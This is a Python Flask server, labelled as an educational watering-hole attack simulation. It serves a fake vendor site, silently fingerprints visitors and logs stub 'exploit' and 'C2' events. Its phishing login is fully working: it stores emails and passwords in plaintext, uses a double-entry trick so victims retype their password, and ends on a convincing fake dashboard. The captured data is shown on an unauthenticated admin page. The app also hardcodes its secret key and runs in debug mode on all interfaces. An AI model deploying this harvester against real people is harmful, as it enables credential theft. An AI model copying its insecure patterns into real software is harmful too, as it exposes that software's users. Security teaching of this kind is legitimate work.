"""
Watering Hole Attack Simulation - Educational InfoSec Demo
Flask backend: serves fake vendor page, logs visitor fingerprints, serves payload.
FOR EDUCATIONAL USE ONLY - controlled lab environment

Attack phases covered:
  1. Reconnaissance  — beacon.js fingerprints every visitor silently
  2. Targeting       — exploit.js scores the visitor profile; only matching
                       targets proceed to exploitation
  3. Exploitation    — simulated drive-by browser exploit logged via /api/exploit
  4. C2 Check-in     — simulated malware beacon logged via /api/c2
  5. Exfiltration    — trojanized download (/download) or credential harvest (/login)

New in v2:
  /api/exploit  — receives drive-by exploit simulation events from exploit.js
  /api/c2       — receives simulated C2 check-ins from 'infected' visitors
  /admin        — updated with exploit/C2 panels and kill chain visualization
"""

import sqlite3
import os
import json
from datetime import datetime, timezone
from flask import Flask, render_template, request, jsonify, send_from_directory, redirect, session

app = Flask(__name__)
# Secret key needed for session cookies (used to pass the captured email to the
# fake dashboard after the double-entry trick completes on attempt #2).
app.secret_key = "wh-sim-educational-lab-key"

DB_PATH = os.path.join(os.path.dirname(__file__), "data", "visitors.db")
DOWNLOAD_DIR = os.path.join(os.path.dirname(__file__), "downloads")


def get_db():
    conn = sqlite3.connect(DB_PATH)
    conn.row_factory = sqlite3.Row
    return conn


def init_db():
    os.makedirs(os.path.dirname(DB_PATH), exist_ok=True)
    os.makedirs(DOWNLOAD_DIR, exist_ok=True)
    conn = get_db()

    # ── Original tables ──────────────────────────────────────────────────────

    conn.execute("""
        CREATE TABLE IF NOT EXISTS visits (
            id          INTEGER PRIMARY KEY AUTOINCREMENT,
            timestamp   TEXT NOT NULL,
            ip          TEXT,
            user_agent  TEXT,
            referrer    TEXT,
            fingerprint TEXT,
            event_type  TEXT DEFAULT 'page_load'
        )
    """)

    conn.execute("""
        CREATE TABLE IF NOT EXISTS credentials (
            id          INTEGER PRIMARY KEY AUTOINCREMENT,
            timestamp   TEXT NOT NULL,
            ip          TEXT,
            user_agent  TEXT,
            email       TEXT,
            password    TEXT,
            attempt     INTEGER DEFAULT 1
        )
    """)

    # ── NEW: Drive-by exploit attempt log ────────────────────────────────────
    # Records each time exploit.js evaluates a visitor and fires an exploit.
    # target_matched=1 means the visitor's OS/browser matched the attack profile.
    # result='success' means the simulated exploit chain completed.
    # In a real watering hole this table would correspond to actual browser
    # exploits (JS engine vulns, plugin CVEs) firing without user interaction.
    conn.execute("""
        CREATE TABLE IF NOT EXISTS exploit_attempts (
            id                INTEGER PRIMARY KEY AUTOINCREMENT,
            timestamp         TEXT NOT NULL,
            ip                TEXT,
            user_agent        TEXT,
            target_matched    INTEGER DEFAULT 0,
            exploit_type      TEXT,
            result            TEXT DEFAULT 'no_match',
            targeting_score   INTEGER DEFAULT 0,
            targeting_reasons TEXT
        )
    """)

    # ── NEW: C2 (Command & Control) beacon log ────────────────────────────────
    # Records simulated malware check-ins that fire after a successful exploit.
    # session_id is a random hex string that uniquely identifies the 'implant'.
    # sim_hostname / sim_username are plausible values generated client-side;
    # in real malware these would be read from the OS via WMI / /etc/passwd.
    # The C2 response stub ({"task":"sleep"}) mirrors real C2 protocol patterns.
    conn.execute("""
        CREATE TABLE IF NOT EXISTS c2_beacons (
            id            INTEGER PRIMARY KEY AUTOINCREMENT,
            timestamp     TEXT NOT NULL,
            ip            TEXT,
            user_agent    TEXT,
            session_id    TEXT,
            platform      TEXT,
            screen        TEXT,
            timezone      TEXT,
            language      TEXT,
            sim_hostname  TEXT,
            sim_username  TEXT,
            implant_ver   TEXT,
            check_in_type TEXT,
            raw_payload   TEXT
        )
    """)

    conn.commit()
    conn.close()


def log_event(ip, user_agent, referrer, fingerprint, event_type="page_load"):
    """Insert a row into the unified visits/events timeline."""
    conn = get_db()
    conn.execute(
        "INSERT INTO visits (timestamp, ip, user_agent, referrer, fingerprint, event_type)"
        " VALUES (?,?,?,?,?,?)",
        (datetime.now(timezone.utc).isoformat(), ip, user_agent,
         referrer, json.dumps(fingerprint), event_type)
    )
    conn.commit()
    conn.close()


# ── Routes ──────────────────────────────────────────────────────────────────

@app.route("/")
def index():
    """Serve the fake vendor landing/download page."""
    return render_template("index.html")


@app.route("/api/beacon", methods=["POST"])
def beacon():
    """
    Receives visitor fingerprint data from beacon.js.
    Logs: IP, UA, screen size, timezone, language, referrer, cookies enabled.

    ATTACK PHASE 1 — Reconnaissance
    Passive data collection that fires on every page load.
    This data also feeds the targeting decision in exploit.js.
    """
    data = request.get_json(silent=True) or {}
    ip = request.headers.get("X-Forwarded-For", request.remote_addr)
    ua = request.headers.get("User-Agent", "unknown")
    referrer = request.headers.get("Referer", data.get("referrer", "direct"))

    fingerprint = {
        "screen":       data.get("screen"),
        "timezone":     data.get("timezone"),
        "language":     data.get("language"),
        "platform":     data.get("platform"),
        "cookies":      data.get("cookies"),
        "do_not_track": data.get("doNotTrack"),
        "color_depth":  data.get("colorDepth"),
        "plugins":      data.get("plugins"),
    }

    log_event(ip, ua, referrer, fingerprint, event_type="page_load")
    return jsonify({"status": "ok"})


@app.route("/api/exploit", methods=["POST"])
def exploit():
    """
    Receives drive-by exploit simulation events from exploit.js.

    ATTACK PHASES 2 & 3 — Targeting + Exploitation
      - exploit.js scores the visitor's browser/OS against targeting criteria
      - If score >= threshold, a simulated browser exploit fires silently
      - target_matched=1 / result='success' means the full chain ran

    In a real watering hole this endpoint would instead *serve* a browser
    exploit (JS engine 0-day, plugin CVE, etc.) without any user interaction.
    The victim would never see a prompt or download dialog.
    """
    data = request.get_json(silent=True) or {}
    ip = request.headers.get("X-Forwarded-For", request.remote_addr)
    ua = request.headers.get("User-Agent", "unknown")

    conn = get_db()
    conn.execute(
        """INSERT INTO exploit_attempts
           (timestamp, ip, user_agent, target_matched, exploit_type,
            result, targeting_score, targeting_reasons)
           VALUES (?,?,?,?,?,?,?,?)""",
        (
            datetime.now(timezone.utc).isoformat(),
            ip, ua,
            int(data.get("target_matched", 0)),
            data.get("exploit_type", "unknown"),
            data.get("result", "no_match"),
            int(data.get("targeting_score", 0)),
            json.dumps(data.get("targeting_reasons", [])),
        )
    )
    conn.commit()
    conn.close()

    # Mirror into the unified event timeline for the kill chain view
    log_event(ip, ua, request.headers.get("Referer", "direct"),
              {"result": data.get("result"), "type": data.get("exploit_type")},
              event_type="exploit")

    return jsonify({"status": "ok"})


@app.route("/api/c2", methods=["POST"])
def c2_beacon():
    """
    Receives simulated C2 (Command & Control) check-ins.

    ATTACK PHASE 4 — Persistence / C2 Establishment
      - Fires ~800ms after a successful simulated exploit
      - session_id uniquely identifies the 'implant instance'
      - Simulated hostname/username mirror what real malware reads from the OS

    In a real attack:
      - The C2 request goes to an external server (often domain-fronted or
        disguised as CDN traffic to evade firewall inspection)
      - The server returns a task queue (keylog, screenshot, lateral move…)
      - Subsequent heartbeat beacons keep the C2 channel alive

    The stub response {"task": "sleep", "interval": 300} mimics real C2
    protocol design — implant polls back every 5 minutes.
    """
    data = request.get_json(silent=True) or {}
    ip = request.headers.get("X-Forwarded-For", request.remote_addr)
    ua = request.headers.get("User-Agent", "unknown")

    conn = get_db()
    conn.execute(
        """INSERT INTO c2_beacons
           (timestamp, ip, user_agent, session_id, platform, screen,
            timezone, language, sim_hostname, sim_username,
            implant_ver, check_in_type, raw_payload)
           VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?)""",
        (
            datetime.now(timezone.utc).isoformat(),
            ip, ua,
            data.get("session_id", ""),
            data.get("platform", ""),
            data.get("screen", ""),
            data.get("timezone", ""),
            data.get("language", ""),
            data.get("sim_hostname", ""),
            data.get("sim_username", ""),
            data.get("implant_ver", ""),
            data.get("check_in_type", "initial"),
            json.dumps(data),
        )
    )
    conn.commit()
    conn.close()

    # Mirror into the event timeline
    log_event(ip, ua, request.headers.get("Referer", "direct"),
              {"session": data.get("session_id"), "host": data.get("sim_hostname")},
              event_type="c2")

    # Real C2 would return a task here; stub response for the simulation
    return jsonify({"status": "ok", "task": "sleep", "interval": 300})


@app.route("/download")
def download():
    """
    Simulates serving a trojanized installer.
    Logs the download event, then serves the harmless payload.

    ATTACK PHASE 5 (social-engineering vector) — Exfiltration / Payload Delivery
    Note: a real watering hole auto-exploits via the browser (see exploit.js).
    This route represents the fallback: a user who manually clicks "Download"
    and runs the installer, which would contain a bundled RAT or backdoor.
    """
    ip = request.headers.get("X-Forwarded-For", request.remote_addr)
    ua = request.headers.get("User-Agent", "unknown")
    referrer = request.headers.get("Referer", "direct")

    log_event(ip, ua, referrer, {}, event_type="download")
    return send_from_directory(DOWNLOAD_DIR, "NetScanPro_Setup.exe", as_attachment=True)


@app.route("/login", methods=["GET"])
def login():
    """Fake account portal login page."""
    error = request.args.get("error")
    return render_template("login.html", error=error)


@app.route("/login", methods=["POST"])
def login_post():
    """
    Captures submitted credentials.
    Classic double-entry trick: always return 'invalid password'
    so the victim re-enters, giving a second capture to confirm the first.

    ATTACK PHASE 5 (credential harvesting) — Exfiltration
    Real phishing portals use the same technique; the second entry confirms
    the password wasn't mistyped, increasing attacker confidence in the data.
    """
    ip = request.headers.get("X-Forwarded-For", request.remote_addr)
    ua = request.headers.get("User-Agent", "unknown")
    email = request.form.get("email", "").strip()
    password = request.form.get("password", "")

    conn = get_db()
    prior = conn.execute(
        "SELECT COUNT(*) FROM credentials WHERE ip=?", (ip,)
    ).fetchone()[0]
    attempt = prior + 1

    conn.execute(
        "INSERT INTO credentials"
        " (timestamp, ip, user_agent, email, password, attempt)"
        " VALUES (?,?,?,?,?,?)",
        (datetime.now(timezone.utc).isoformat(), ip, ua, email, password, attempt)
    )
    conn.commit()
    conn.close()

    log_event(ip, ua, request.headers.get("Referer", "direct"),
              {"email": email}, event_type="credential")

    if attempt == 1:
        # First attempt — reject so the victim re-enters, confirming the password
        # wasn't a typo. Classic double-entry trick: first capture is now secured.
        return redirect("/login?error=1")
    else:
        # Second (or later) attempt — "accept" and redirect to the fake dashboard.
        # Real phishing pages do exactly this: the victim assumes they mistyped the
        # first time and never suspects both entries were captured.
        session["user_email"] = email
        return redirect("/dashboard")


@app.route("/dashboard")
def dashboard():
    """
    Fake account dashboard shown after the double-entry credential capture.
    Victim lands here believing they successfully logged in.

    ATTACK PHASE 5 — Exfiltration (credential harvesting complete)
    Redirecting to a convincing post-login page prevents the victim from
    realising anything went wrong and stops them from changing their password.
    """
    email = session.get("user_email", "user@company.com")
    username = email.split("@")[0] if "@" in email else email
    return render_template("dashboard.html", email=email, username=username)


@app.route("/admin")
def admin():
    """
    Admin dashboard — shows all captured data and per-IP kill chain view.

    In a real attack this panel would live on a completely separate server
    with authentication; it would never be reachable from the victim-facing
    domain. Removed from the public nav in this simulation.
    """
    conn = get_db()

    visit_rows = conn.execute(
        "SELECT * FROM visits ORDER BY id DESC LIMIT 500"
    ).fetchall()

    cred_rows = conn.execute(
        "SELECT * FROM credentials ORDER BY id DESC LIMIT 500"
    ).fetchall()

    exploit_rows = conn.execute(
        "SELECT * FROM exploit_attempts ORDER BY id DESC LIMIT 500"
    ).fetchall()

    c2_rows = conn.execute(
        "SELECT * FROM c2_beacons ORDER BY id DESC LIMIT 500"
    ).fetchall()

    # Fetch all event rows (unfiltered) for accurate kill chain stage tracking
    all_event_rows = conn.execute(
        "SELECT ip, event_type, timestamp FROM visits ORDER BY id ASC"
    ).fetchall()

    conn.close()

    # ── Deserialize JSON fields ──
    visits = []
    for row in visit_rows:
        v = dict(row)
        try:
            v["fingerprint"] = json.loads(v["fingerprint"] or "{}")
        except Exception:
            v["fingerprint"] = {}
        visits.append(v)

    credentials = [dict(r) for r in cred_rows]

    exploits = []
    for row in exploit_rows:
        e = dict(row)
        try:
            e["targeting_reasons"] = json.loads(e.get("targeting_reasons") or "[]")
        except Exception:
            e["targeting_reasons"] = []
        exploits.append(e)

    c2_beacons_list = [dict(r) for r in c2_rows]

    # ── Stats ──
    stats = {
        "total_visits":      len([v for v in visits if v["event_type"] == "page_load"]),
        "total_downloads":   len([v for v in visits if v["event_type"] == "download"]),
        "total_credentials": len(credentials),
        "unique_ips":        len(set(v["ip"] for v in visits)),
        "exploit_attempts":  len(exploits),
        "exploit_successes": len([e for e in exploits if e["result"] == "success"]),
        "c2_beacons":        len(c2_beacons_list),
    }

    # ── Kill chain computation ────────────────────────────────────────────────
    # For each unique source IP, determine which attack phases were completed.
    # Stages: RECON → TARGET EVAL → EXPLOIT → C2 → EXFIL
    #
    # This gives instructors a bird's-eye view of how far each victim
    # progressed through the attack kill chain during a demo session.
    kill_chains = {}

    for row in all_event_rows:
        ip = row["ip"] or "unknown"
        ts = row["timestamp"]
        ev = row["event_type"]

        if ip not in kill_chains:
            kill_chains[ip] = _new_kc_entry(ip, ts)
        _update_kc_ts(kill_chains[ip], ts)

        if ev == "page_load":
            kill_chains[ip]["recon"] = True
        elif ev in ("download", "credential"):
            kill_chains[ip]["exfil"] = True
        elif ev == "exploit":
            kill_chains[ip]["target_eval"] = True
        elif ev == "c2":
            kill_chains[ip]["c2"] = True

    # exploit_attempts table has the success flag — use it for the exploit stage
    for e in exploits:
        ip = e["ip"] or "unknown"
        if ip not in kill_chains:
            kill_chains[ip] = _new_kc_entry(ip, e["timestamp"])
        kill_chains[ip]["target_eval"] = True
        if e["result"] == "success":
            kill_chains[ip]["exploit"] = True

    for c in c2_beacons_list:
        ip = c["ip"] or "unknown"
        if ip not in kill_chains:
            kill_chains[ip] = _new_kc_entry(ip, c["timestamp"])
        kill_chains[ip]["c2"] = True

    kill_chains_list = sorted(
        kill_chains.values(),
        key=lambda x: x["last_seen"],
        reverse=True,
    )

    return render_template(
        "admin.html",
        visits=visits,
        credentials=credentials,
        exploits=exploits,
        c2_beacons=c2_beacons_list,
        kill_chains=kill_chains_list,
        stats=stats,
    )


def _new_kc_entry(ip, ts):
    """Return a blank kill chain record for a new IP."""
    return {
        "ip":          ip,
        "recon":       False,
        "target_eval": False,
        "exploit":     False,
        "c2":          False,
        "exfil":       False,
        "first_seen":  ts,
        "last_seen":   ts,
    }


def _update_kc_ts(entry, ts):
    """Keep first_seen / last_seen accurate as events are processed."""
    if ts < entry["first_seen"]:
        entry["first_seen"] = ts
    if ts > entry["last_seen"]:
        entry["last_seen"] = ts


@app.route("/admin/clear", methods=["POST"])
def clear_logs():
    """Wipe all captured data across all tables."""
    conn = get_db()
    conn.execute("DELETE FROM visits")
    conn.execute("DELETE FROM credentials")
    conn.execute("DELETE FROM exploit_attempts")
    conn.execute("DELETE FROM c2_beacons")
    conn.commit()
    conn.close()
    return redirect("/admin")


if __name__ == "__main__":
    init_db()
    print("[*] Watering Hole Simulation running at http://127.0.0.1:5000")
    print("[*] Admin dashboard: http://127.0.0.1:5000/admin")
    print("[!] FOR EDUCATIONAL USE IN CONTROLLED LAB ONLY")
    app.run(debug=True, host="0.0.0.0", port=5000)
